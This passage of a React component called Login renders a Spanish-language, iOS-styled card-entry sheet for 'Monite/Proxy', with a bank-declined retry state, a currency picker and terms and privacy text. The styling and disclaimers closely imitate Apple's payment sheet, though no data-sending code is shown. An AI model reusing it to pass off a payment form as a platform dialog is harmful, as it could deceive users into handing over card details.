                          />
                        </div>
                      </div>

                      <div className="mt-4 overflow-hidden rounded-[12px] bg-[#2c2c2e]">
                        <div className={row}>
                          <span className="flex shrink-0 items-center gap-[5px] text-[15px] text-white">
                            <span className="text-[17px] leading-none">{country.flag}</span>
                            <span className="tabular-nums text-[#8e8e93]">+{country.dial}</span>
                          </span>
                          <input
                            id="phone"
                            type="tel"
                            placeholder="Teléfono (opcional)"
                            value={phone}
                            onChange={(e) => setPhone(e.target.value.replace(/[^\d\s-]/g, "").slice(0, 15))}
                            autoComplete="tel"
                            inputMode="tel"
                            className={`${input} pl-0 text-left`}
                          />
                        </div>
                      </div>

                      <div className="mt-4 flex items-center gap-3 rounded-[12px] bg-[#2c2c2e] px-4 py-[11px]">
                        <span className="min-w-0 flex-1 text-[15.5px] leading-snug text-white">Guardar esta forma de pago</span>
                        <button
                          type="button"
                          role="switch"
                          aria-checked={save}
                          aria-label="Guardar esta forma de pago"
                          onClick={() => setSave((v) => !v)}
                          className={`relative h-[31px] w-[51px] shrink-0 rounded-full transition-colors duration-200 ease-out ${save ? "bg-[#30d158]" : "bg-[#48484a]"}`}
                        >
                          <span
                            className="absolute top-[2px] h-[27px] w-[27px] rounded-full bg-white shadow-[0_2px_4px_rgba(0,0,0,0.35)] transition-[left] duration-200 ease-out"
                            style={{ left: save ? "22px" : "2px" }}
                          />
                        </button>
                      </div>

                      {error && (
                        <p
                          role="alert"
                          style={{ animation: "vh-shake .28s ease-out" }}
                          className="mt-3 flex items-start gap-1.5 px-1 text-[13.5px] leading-snug text-[#ff453a]"
                        >
                          <AlertCircle className="mt-[2px] h-3.5 w-3.5 shrink-0" /> {error}
                        </p>
                      )}

                      <div className="mt-5 space-y-3.5 px-1 text-[13.5px] leading-[1.5] text-[#8e8e93]">
                        <p>Es posible que tu forma de pago se use para confirmar tu edad y tu elegibilidad para los servicios de Monite.</p>
                        <p>Es posible que se use tu dirección IP para calcular tu ubicación, lo cual ayuda a determinar la configuración regional requerida para tu cuenta.</p>
                        <p>
                          No se te cobrará nada hasta que realices una compra. Autorizas a Monite a realizar cargos a esta forma de pago por las transacciones con costo y, si hay algún problema, a usar tu siguiente forma de pago elegible.{" "}
                          <button type="button" onClick={() => setLegal("terms")} className="text-[#0a84ff] active:opacity-60">Obtén detalles…</button>
                        </p>
                        <p>
                          Al continuar aceptas las{" "}
                          <button type="button" onClick={() => setLegal("terms")} className="text-[#0a84ff] active:opacity-60">Condiciones</button>{" "}
                          y la{" "}
                          <button type="button" onClick={() => setLegal("privacy")} className="text-[#0a84ff] active:opacity-60">Política de privacidad</button>.
                        </p>
                        <p>Si esta forma de pago ya está asociada a otra cuenta, es posible que se le notifique al titular de esa cuenta.</p>
                      </div>
                    </div>

                    {incomplete && (
                      <div
                        id="vh-declined"
                        role="alert"
                        className="vh-in mt-5 flex items-start gap-3 rounded-[12px] bg-[#2c2c2e] p-[13px]"
                      >
                        <span className="flex h-[22px] w-[22px] shrink-0 items-center justify-center rounded-full border border-[#ff453a]/45">
                          <TriangleAlert className="h-[13px] w-[13px] text-[#ff453a]" strokeWidth={2.4} />
                        </span>
                        <div className="min-w-0">
                          <p className="text-[14.5px] font-semibold leading-tight text-white">Pago incompleto</p>
                          <p className="mt-[3px] text-[13.5px] leading-snug text-[#8e8e93]">
                            No se pudo completar la compra. Tu banco no autorizó el cargo.
                          </p>
                        </div>
                      </div>
                    )}

                    {incomplete ? (
                      <button
                        type="button"
                        onClick={retry}
                        className="mt-3 flex h-[50px] w-full items-center justify-center gap-2 rounded-[12px] bg-[#0a84ff] text-[17px] font-semibold text-white transition-opacity duration-200 active:opacity-80"
                      >
                        <RotateCcw className="h-[17px] w-[17px]" strokeWidth={2.6} /> Reintentar
                      </button>
                    ) : (
                      <button
                        type="submit"
                        disabled={loading}
                        className="mt-6 flex h-[50px] w-full items-center justify-center gap-2 rounded-[12px] bg-[#0a84ff] text-[17px] font-semibold text-white transition-opacity duration-200 active:opacity-80 disabled:opacity-60"
                      >
                        {loading ? (
                          <>
                            <span className="h-[17px] w-[17px] animate-spin rounded-full border-2 border-white/40 border-t-white" />
                            Procesando…
                          </>
                        ) : (
                          "Agregar tarjeta"
                        )}
                      </button>
                    )}

                    <p className="mt-3 flex items-center justify-center gap-1.5 text-[12px] text-[#6d6d72]">
                      <Lock className="h-3 w-3" /> Conexión cifrada
                    </p>
                  </div>
                </div>
              </form>
            </div>
          )}
        </div>
      )}

      {/* ---------- HOJAS LEGALES (compartidas) ---------- */}
      {legal && (
        <div className="fixed inset-0 z-[60] flex items-end justify-center">
          <div className="vh-veil absolute inset-0 bg-black/55" onClick={() => setLegal(null)} />
          <div
            className={`vh-sheet relative flex max-h-[86dvh] w-full max-w-[430px] flex-col overflow-hidden rounded-t-[18px] pb-[env(safe-area-inset-bottom)] ${
              design === "ios" ? "bg-[#1c1c1e]" : "bg-white"
            }`}
          >
            <div className={`flex items-center justify-between border-b px-4 py-3 ${design === "ios" ? "border-white/[0.08]" : "border-[#ececec]"}`}>
              <h2 className={`text-[17px] font-semibold ${design === "ios" ? "text-white" : "text-[#1a1a1a]"}`}>
                {legal === "details" ? "Detalles" : legal === "terms" ? "Condiciones" : "Privacidad"}
              </h2>
              <button
                type="button"
                onClick={() => setLegal(null)}
                aria-label="Cerrar"
                className={`flex h-[30px] w-[30px] items-center justify-center rounded-full transition-colors duration-200 ${
                  design === "ios" ? "bg-[#2c2c2e] text-[#8e8e93] active:bg-[#3a3a3c]" : "bg-[#f2f2f2] text-[#6b6b6b] active:bg-[#e6e6e6]"
                }`}
              >
                <X className="h-4 w-4" strokeWidth={2.6} />
              </button>
            </div>

            <div className="overflow-y-auto px-4 py-4">
              {legal === "details" && (
                <div className="space-y-4">
                  <div className={`rounded-[12px] p-4 ${design === "ios" ? "bg-[#2c2c2e]" : "bg-[#f7f7f7]"}`}>
                    <div className={`flex items-center justify-between text-[15px] ${design === "ios" ? "text-white" : "text-[#1a1a1a]"}`}>
                      <span>Monite/Proxy</span>
                      <span className="tabular-nums">{amountDue}</span>
                    </div>
                    <div className={`mt-2 flex items-center justify-between text-[13.5px] ${design === "ios" ? "text-[#8e8e93]" : "text-[#6b6b6b]"}`}>
                      <span>{annual ? "Facturación anual" : "Facturación mensual"}</span>
                      <span className="tabular-nums">{monthly} / mes</span>
                    </div>
                  </div>

                  <div>
                    <p className={`mb-2 text-[13px] font-medium uppercase tracking-[0.03em] ${design === "ios" ? "text-[#8e8e93]" : "text-[#8a8a8a]"}`}>Moneda</p>
                    <div className="grid grid-cols-2 gap-2">
                      {(["HNL", "USD"] as const).map((cur) => {
                        const on = currency === cur;
                        return (
                          <button
                            key={cur}
                            type="button"
                            onClick={() => setCurrency(cur)}
                            className={`flex h-[46px] items-center justify-center gap-2 rounded-[10px] text-[16px] transition-colors duration-200 ${
                              design === "ios"
                                ? on ? "border-[1.5px] border-[#0a84ff] bg-[#0a84ff]/12 text-white" : "bg-[#2c2c2e] text-white"
                                : on ? "border-[1.5px] border-[#5b4ce0] bg-[#5b4ce0]/8 text-[#1a1a1a]" : "bg-[#f4f4f4] text-[#1a1a1a]"
                            }`}
                          >
                            <span>{cur === "HNL" ? "🇭🇳" : "🇺🇸"}</span>{cur}
                          </button>
                        );
                      })}
                    </div>
                  </div>

                  <div className={`flex items-center gap-3 rounded-[12px] px-4 py-3 ${design === "ios" ? "bg-[#2c2c2e]" : "bg-[#f7f7f7]"}`}>
                    <div className="min-w-0 flex-1">
                      <p className={`text-[15px] ${design === "ios" ? "text-white" : "text-[#1a1a1a]"}`}>Ahorra 16% con facturación anual</p>
                      <p className={`mt-0.5 text-[13px] ${design === "ios" ? "text-[#8e8e93]" : "text-[#6b6b6b]"}`}>
                        {monthly}/mes · {currency} {(ANNUAL_PRICE * 12 * (currency === "HNL" ? HNL_RATE : 1)).toFixed(2)} al año
                      </p>
                    </div>
                    <button
                      type="button"
                      role="switch"
                      aria-checked={annual}
                      onClick={() => setAnnual((v) => !v)}
                      className={`relative h-[31px] w-[51px] shrink-0 rounded-full transition-colors duration-200 ease-out ${
                        annual ? "bg-[#30d158]" : design === "ios" ? "bg-[#48484a]" : "bg-[#d0d0d0]"
                      }`}
                    >
                      <span
                        className="absolute top-[2px] h-[27px] w-[27px] rounded-full bg-white transition-[left] duration-200 ease-out"
                        style={{ left: annual ? "22px" : "2px" }}
                      />
                    </button>
                  </div>

                  <p className={`text-[13.5px] leading-relaxed ${design === "ios" ? "text-[#8e8e93]" : "text-[#6b6b6b]"}`}>
                    1 USD = 27.9562 HNL. Los cargos pueden variar según los tipos de cambio del emisor.
                  </p>
                  <p className={`text-[13.5px] leading-relaxed ${design === "ios" ? "text-[#8e8e93]" : "text-[#6b6b6b]"}`}>
                    Se hará un cargo de {amountDue} al confirmar. La suscripción se renueva automáticamente y puedes cancelarla cuando quieras desde tu cuenta.
                  </p>
                </div>
              )}

              {(legal === "terms" || legal === "privacy") && (
                <div className={`space-y-3.5 text-[14px] leading-[1.55] ${design === "ios" ? "text-[#c7c7cc]" : "text-[#3f3f3f]"}`}>
                  <p className={design === "ios" ? "text-[#8e8e93]" : "text-[#8a8a8a]"}>Última actualización: {new Date().toLocaleDateString()}</p>
                  {legal === "terms" ? (
                    <>
                      <p>Al agregar una forma de pago autorizas a Monite a guardar los datos de la tarjeta para las compras que realices dentro del servicio.</p>
                      <p>No se realiza ningún cargo al agregar la tarjeta. El cargo se efectúa únicamente cuando confirmas una compra.</p>
                      <p>La suscripción se renueva de forma automática por periodos iguales hasta que la canceles. La cancelación surte efecto al final del periodo en curso.</p>
                      <p>Si el cobro falla, se intentará con la siguiente forma de pago disponible en tu cuenta. Puedes actualizar o eliminar la tarjeta en cualquier momento.</p>
                      <p>Los reembolsos se evalúan caso por caso y se procesan al mismo medio de pago utilizado, en un plazo de hasta 10 días hábiles.</p>
                      <p>El servicio se entrega de forma digital e inmediata; el acceso es personal y no transferible.</p>
                    </>
                  ) : (
                    <>
                      <p>Recopilamos los datos de la tarjeta y la dirección de facturación para procesar el cobro y validar la operación.</p>
                      <p>La dirección IP se usa para estimar la ubicación y ajustar la configuración regional de tu cuenta.</p>
                      <p>Los datos de la tarjeta se transmiten cifrados mediante TLS y no se almacenan en texto plano.</p>
                      <p>No vendemos tus datos. Solo se comparten con el procesador de pagos y el banco emisor para completar la transacción.</p>
                      <p>Puedes solicitar la eliminación de tus datos escribiendo al soporte.</p>
                    </>
                  )}
                </div>
              )}
            </div>

            <div className={`border-t px-4 py-3 ${design === "ios" ? "border-white/[0.08]" : "border-[#ececec]"}`}>
              <button
                type="button"
                onClick={() => setLegal(null)}
                className={`h-[46px] w-full rounded-[12px] text-[16px] font-semibold transition-colors duration-200 ${
                  design === "ios" ? "bg-[#2c2c2e] text-[#0a84ff] active:bg-[#3a3a3c]" : "bg-[#f2f2f2] text-[#5b4ce0] active:bg-[#e6e6e6]"
                }`}
              >
                Listo
              </button>
            </div>
          </div>
        </div>
      )}

      <VideoModal
        open={videoOpen}
        onClose={() => setVideoOpen(false)}
        src={EXAMPLE_VIDEO}
        title={t("demo")}
      />
    </div>
  );
};

export default Login;